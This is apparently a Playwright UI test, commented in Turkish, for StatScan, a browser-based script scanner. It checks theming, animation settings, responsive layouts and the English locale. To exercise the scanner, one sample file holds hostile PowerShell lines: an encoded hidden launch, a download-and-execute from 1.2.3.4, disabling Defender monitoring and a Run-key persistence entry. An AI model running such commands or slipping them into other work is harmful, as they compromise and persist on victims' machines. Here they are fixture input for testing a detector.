// StatScan SİNYAL arayüz testi (Playwright): kapsamlı tema, sade düzen, açık/koyu,
// hareket azaltma, animasyon anahtarı, 1440/1160/1024/390 düzenleri ve gerçek tarama sonucu.
import { createRequire } from 'node:module'; const require = createRequire(import.meta.url); const { chromium } = require('playwright');
import fs from 'node:fs'; import path from 'node:path'; import { fileURLToPath } from 'node:url';
let bad = 0; const ok = (c, m) => { console.log((c ? 'OK   ' : 'FAIL ') + m); if (!c) bad++; };
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..'); const URL = new globalThis.URL('../../app/StatScan.html', import.meta.url).href + '#/statscan';
const css = fs.readFileSync(path.join(ROOT, 'app/theme/statscan.css'), 'utf8');
ok(/StatScan · SİNYAL/.test(css) && /#app-statscan\s*\{/.test(css), 'tema ayrı dosyada ve yalnız #app-statscan kapsamında');
ok(!/(^|\})\s*(body|html|:root|\.topbar|\.drop|\.card)\s*\{/m.test(css), 'statscan.css içinde kapsamsız genel seçici yok');
const b = await chromium.launch({ args: ['--no-sandbox'] });
const mk = async (vp, { reduced = false, fxOff = false, en = false } = {}) => {
  const ctx = await b.newContext({ viewport: vp, reducedMotion: reduced ? 'reduce' : 'no-preference' });
  if (fxOff || en) await ctx.addInitScript(([fx, language]) => { try { if (fx) localStorage.setItem('kovan.fx', '0'); if (language) localStorage.setItem('kovan.lang', 'en'); } catch (e) { /* yok */ } }, [fxOff, en]);
  const pg = await ctx.newPage(); pg.errs = []; pg.on('pageerror', (e) => pg.errs.push(e.message)); pg.on('console', (m) => m.type() === 'error' && pg.errs.push(m.text()));
  await pg.goto(URL); await pg.waitForTimeout(1700); return pg;
};
const anim = (pg, sel, pseudo) => pg.evaluate(([s, p]) => { const e = document.querySelector(s); return e ? getComputedStyle(e, p || null).animationName : 'YOK'; }, [sel, pseudo]);
const overflow = (pg) => pg.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
const rect = (pg, sel) => pg.evaluate((s) => { const r = document.querySelector(s).getBoundingClientRect(); return { x: r.x, y: r.y, w: r.width, h: r.height }; }, sel);

/* 1) masaüstü koyu tema, kapsamlı renkler, düzen ve hareket */
let pg = await mk({ width: 1440, height: 900 });
ok(await overflow(pg) === 0, '1440px: yatay taşma yok');
const pal = await pg.evaluate(() => {
  const app = getComputedStyle(document.querySelector('#app-statscan')); const root = getComputedStyle(document.documentElement);
  return { appAccent: app.getPropertyValue('--accent').trim(), appBg: app.getPropertyValue('--bg').trim(), rootAccent: root.getPropertyValue('--accent').trim(), scope: !!document.querySelector('#app-statscan .ss-scope'), amber: !!document.querySelector('#app-statscan .drop .amber-object'), cols: app.gridTemplateColumns };
});
ok(pal.appAccent.toLowerCase() === '#d2fb4f' && pal.appBg.toLowerCase() === '#060a0c', 'StatScan kendi SİNYAL paletini kullanır (asit limonu + mürekkep)');
ok(pal.rootAccent.trim().toLowerCase() !== pal.appAccent.toLowerCase(), 'tema Kovan kök paletine sızmaz (kapsam korunur)');
ok(pal.scope && !pal.amber, 'hero: sinyal kapsamı var, eski kehribar nesnesi StatScan içinde yok');
const lay = await pg.evaluate(() => { const q = (s) => document.querySelector(s).getBoundingClientRect(); const l = q('#app-statscan .rail-l'), d = q('#drop'), r = q('#app-statscan .rail-r'), top = q('#app-statscan .topbar'); return { lx: l.x, lw: l.width, dx: d.x, dy: d.y, dw: d.width, ry: r.y, rh: r.height, top: top.y, sideBySide: d.x > l.right + 8, strip: r.y >= d.bottom + 8 && r.x === d.x }; });
ok(lay.sideBySide && lay.lw >= 270 && lay.lw <= 300 && lay.dw >= 700, '1440px: sol kontrol sütunu + geniş sahne (iki sütun)');
ok(lay.strip && lay.rh < 200, 'durum + oturum tek yatay şeritte, sahnenin altında');
const an = async () => ({ sweep: await anim(pg, '.sc-sweep'), halo: await anim(pg, '.sc-halo'), wave: await anim(pg, '.sc-wave .w-live'), core: await anim(pg, '.sc-core'), blip: await anim(pg, '.sc-blip.b1'), lens: await anim(pg, '.scan-lens', '::after') });
let a = await an();
ok(a.sweep === 'ss-spin' && a.wave === 'ss-wave' && a.core === 'ss-float' && a.blip === 'ss-blip' && a.lens === 'vy-laser', 'animasyonlar açık: radar dönüşü, dalga, çekirdek, uyarılar ve tarama lazeri adları doğru');
await pg.hover('#drop'); await pg.waitForTimeout(120);
ok(await pg.evaluate(() => getComputedStyle(document.querySelector('.sc-sweep')).animationDuration === '4.5s' && getComputedStyle(document.querySelector('.sc-core')).transform !== 'none'), 'hero hover: radar hızlanır, çekirdek kendi ekseninde yanıt verir');
const bracket = async () => pg.evaluate(() => {
  const d = document.querySelector('#drop'), c = getComputedStyle(d, '::before'), dr = d.getBoundingClientRect(), pk = document.querySelector('#drop .pick').getBoundingClientRect();
  const top = parseFloat(c.top), left = parseFloat(c.left), size = parseFloat(c.width);
  const box = { l: dr.left + left, t: dr.top + top, r: dr.left + left + size, b: dr.top + top + size };
  return { top, left, size, anim: c.animationName, bg: c.backgroundImage, overlaps: !(box.r < pk.left || box.b < pk.top || box.l > pk.right || box.t > pk.bottom) };
});
await pg.waitForTimeout(400);
let br = await bracket();
ok(br.top === 14 && br.left === 14 && br.size === 30 && br.anim === 'none' && br.bg === 'none' && !br.overlaps, 'hero köşe braketi hover’da 30px kalır, sabit durur ve butonun üzerine binmez');
await pg.waitForTimeout(900); br = await bracket();
ok(br.top === 14 && br.left === 14 && !br.overlaps, 'hero köşe braketi eski scanline animasyonuyla aşağı kaymaz (0.9 sn sonra hâlâ sol üstte)');

/* açık tema: değişkenler ve yumuşak geçiş */
await pg.evaluate(() => { document.documentElement.dataset.theme = 'light'; }); await pg.waitForTimeout(1100);
const lt = await pg.evaluate(() => { const app = getComputedStyle(document.querySelector('#app-statscan')); const root = getComputedStyle(document.documentElement); return { bg: app.getPropertyValue('--ss-bg').trim(), accentText: app.getPropertyValue('--ss-accent-text').trim(), bgc: app.backgroundColor, rootBg: root.getPropertyValue('--bg').trim(), cover: getComputedStyle(document.querySelector('#app-statscan details.cover')).borderColor, doc: document.documentElement.scrollWidth - document.documentElement.clientWidth }; });
ok(lt.bg.toLowerCase() === '#edf2e6' && lt.accentText.toLowerCase() === '#3a5f00', 'açık tema: SİNYAL paleti aydınlık yüzeylere geçer');
ok(lt.rootBg.toLowerCase() !== lt.bg.toLowerCase(), 'açık tema da yalnız StatScan kapsamında kalır');
ok(lt.doc === 0, 'açık temada yatay taşma yok');
await pg.evaluate(() => { document.documentElement.dataset.theme = 'dark'; }); await pg.waitForTimeout(700);

/* 2) gerçek tarama: kompakt bırakma şeridi, sonuç kartı, telemetri, bulgular, dışa aktarma */
const sample = 'powershell -w hidden -enc SQBFAFgA\nIEX (New-Object Net.WebClient).DownloadString("http://1.2.3.4/x.ps1")\nSet-MpPreference -DisableRealtimeMonitoring $true\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Update /d evil.exe /f\n';
await pg.setInputFiles('#file', { name: 'ornek.ps1', mimeType: 'text/plain', buffer: Buffer.from(sample) });
await pg.waitForSelector('#results .card', { timeout: 30000 }); await pg.waitForTimeout(1800);
ok(await pg.evaluate(() => !!document.querySelector('#results .verdict .risk-symbol') && document.querySelectorAll('#results .find').length > 0 && !!document.querySelector('#results .fbar')), 'gerçek tarama: risk simgesi, bulgu kartları ve süzgeç çubuğu görünür');
const compact = await pg.evaluate(() => { const d = document.querySelector('#drop').getBoundingClientRect(), s = document.querySelector('#app-statscan .ss-scope'); const cap = document.getElementById('capstrip'); const ss = document.querySelector('.sess'); return { dh: d.height, scope: s ? getComputedStyle(s).display : 'yok', cap: cap.getBoundingClientRect().height, sessText: ss.textContent, title: document.querySelector('.result-caption .editorial')?.textContent || '' }; });
ok(compact.dh >= 60 && compact.dh <= 90 && compact.scope === 'none', 'sonuçtan sonra bırakma alanı kompakt şeride dönüşür, kapsam gizlenir');
ok(/1/.test(compact.sessText) && /Bu oturum/i.test(compact.sessText.length ? 'Bu oturum' : '') && compact.cap > 100, 'durum + oturum şeridi tarama özetiyle dolar');
ok(/Tarama/.test(compact.title), 'sonuç başlığı görünür');
const res = await pg.evaluate(() => { const r = document.querySelector('#results').getBoundingClientRect(); const top = document.querySelector('#app-statscan .topbar').getBoundingClientRect(); const rail = document.querySelector('#app-statscan .rail-l'); return { rTop: r.top, topBottom: top.bottom, railPos: getComputedStyle(rail).position, exportOk: !!document.querySelector('#exports button') }; });
ok(res.rTop >= res.topBottom && res.railPos === 'sticky' && res.exportOk, 'sonuç başlığı yapışkan çubuğun altında başlar; ayarlar yapışkan kalır; dışa aktarma düğmeleri var');
ok(await overflow(pg) === 0, 'sonuçlarla 1440px: yatay taşma yok');
await pg.click('#tab-history'); await pg.waitForTimeout(500);
ok(await pg.evaluate(() => !document.querySelector('#view-history').hidden && document.querySelectorAll('#hist-list .hrow').length === 1 && /1\s*kayıt/.test(document.querySelector('#hist-sum').textContent)), 'Geçmiş sekmesi taramayı listeleyip sayar');
await pg.click('#tab-archive'); await pg.waitForTimeout(400);
ok(await pg.evaluate(() => !document.querySelector('#view-archive').hidden && !document.querySelector('#tab-archive').textContent.includes('undefined')), 'Arşiv Ağacı sekmesi açılır');
ok(pg.errs.length === 0, 'StatScan akışı: konsol/sayfa hatası yok ' + pg.errs.slice(0, 2).join(' | '));

/* 3) animasyon anahtarı kapalı ve sistem hareketi azalt */
await pg.close();
pg = await mk({ width: 1280, height: 860 }, { fxOff: true }); a = await an();
ok(a.sweep === 'none' && a.wave === 'none' && a.core === 'none' && a.blip === 'none' && a.lens === 'none', 'Ayarlar: animasyonlar kapalıyken SİNYAL hareketlerinin tamamı durur');
await pg.close();
pg = await mk({ width: 1280, height: 860 }, { reduced: true }); a = await an();
ok(a.sweep === 'none' && a.wave === 'none' && a.core === 'none' && a.blip === 'none' && a.lens === 'none', 'hareketi azalt: SİNYAL hareketlerinin tamamı kapalı');
ok(await pg.evaluate(() => { const s = document.querySelector('.ss-scope'); return s.getBoundingClientRect().width > 180 && getComputedStyle(document.querySelector('.drop-title > em')).opacity === '1'; }), 'hareketi azalt: kapsam ve başlık görünür kalır');
await pg.close();

/* 4) ara genişlikler ve telefon */
pg = await mk({ width: 1160, height: 860 });
ok(await overflow(pg) === 0, '1160px: yatay taşma yok');
const compactDesk = await pg.evaluate(() => { const l = document.querySelector('#app-statscan .rail-l').getBoundingClientRect(), d = document.querySelector('#drop').getBoundingClientRect(), r = document.querySelector('#app-statscan .rail-r').getBoundingClientRect(), c = document.querySelector('#capstrip').getBoundingClientRect(), s = document.querySelector('#sess').getBoundingClientRect(); const ms = [...document.querySelectorAll('.mode')].map((e) => e.getBoundingClientRect()); return { side: l.width >= 270 && d.x > l.right + 8, below: r.top >= d.bottom + 8 && Math.abs(r.width - d.width) < 2, stackedStrip: s.top >= c.bottom - 2, cardsSide: document.querySelectorAll('#capstrip .cap').length === 2 && document.querySelectorAll('#capstrip .cap')[0].getBoundingClientRect().width > 240, modesColumn: ms.every((m, i) => i === 0 || m.top > ms[i - 1].bottom - 1) }; });
ok(compactDesk.side, '1160px: dar masaüstünde sol ayarlar + sahne iki sütun kalır');
ok(compactDesk.below && compactDesk.stackedStrip && compactDesk.cardsSide, '1160px: durum şeridi tek sütuna iner, iki durum kartı sıkışmadan yan yana, oturum altta');
ok(compactDesk.modesColumn, '1160px: sol sütunda modlar dikey kompakt satırlar');
await pg.close();
pg = await mk({ width: 1024, height: 860 });
ok(await overflow(pg) === 0, '1024px: yatay taşma yok');
const tab = await pg.evaluate(() => { const d = document.querySelector('#drop').getBoundingClientRect(), r = document.querySelector('#app-statscan .rail-r').getBoundingClientRect(), ms = [...document.querySelectorAll('.mode')].map((e) => Math.round(e.getBoundingClientRect().top)); const side = document.querySelector('#app-statscan .rail-l'); return { full: Math.abs(d.width - r.width) < 2, below: r.top >= d.bottom + 8, tiles: ms.length === 3 && new Set(ms).size === 1, belowSetup: getComputedStyle(side).display === 'contents' && side.getBoundingClientRect().width === 0 }; });
ok(tab.below && tab.full && tab.belowSetup, '1024px: tek sütun; durum şeridi sahnenin altında, ayarlar sonra gelir');
ok(tab.tiles, '1024px: tarama modları üçlü kompakt karo');
await pg.close();
pg = await mk({ width: 390, height: 844 });
ok(await overflow(pg) === 0, '390px: yatay taşma yok');
const mob = await pg.evaluate(() => { const top = document.querySelector('#app-statscan .topbar').getBoundingClientRect(), d = document.querySelector('#drop').getBoundingClientRect(), sc = document.querySelector('.ss-scope').getBoundingClientRect(), tabs = [...document.querySelectorAll('#app-statscan .tabs button')].map((e) => e.getBoundingClientRect()); const ms = [...document.querySelectorAll('.mode')].map((e) => Math.round(e.getBoundingClientRect().top)); return { topH: top.height, dw: d.width, dh: d.height, scopeAbs: getComputedStyle(document.querySelector('.ss-scope')).position, tabsRow: tabs.every((t) => Math.abs(t.top - tabs[0].top) < 1), tiles: new Set(ms).size === 1, scopeFits: sc.right > d.left && sc.left < d.right }; });
ok(mob.topH > 80 && mob.tabsRow, '390px: üst çubuk iki satır, sekmeler tek sırada');
ok(mob.dw >= 360 && mob.dh >= 270 && mob.scopeAbs === 'absolute' && mob.scopeFits, '390px: hero tam genişlik, sinyal kapsamı arka planda kalır');
ok(mob.tiles, '390px: modlar tek sırada üç karo');
await pg.close();

/* 5) İngilizce arayüzde de düzen bozulmaz */
pg = await mk({ width: 1280, height: 860 }, { en: true });
ok(await pg.evaluate(() => document.documentElement.lang === 'en' && !document.querySelector('#app-statscan').hidden && document.querySelector('#app-statscan h1').textContent.includes('StatScan')), 'EN: StatScan sayfası açılır ve başlık korunur');
ok(await overflow(pg) === 0 && pg.errs.length === 0, 'EN: taşma ve hata yok');
await pg.close();

await b.close(); console.log(bad ? '\n' + bad + ' BAŞARISIZ' : '\nTAMAM'); process.exit(bad ? 1 : 0);
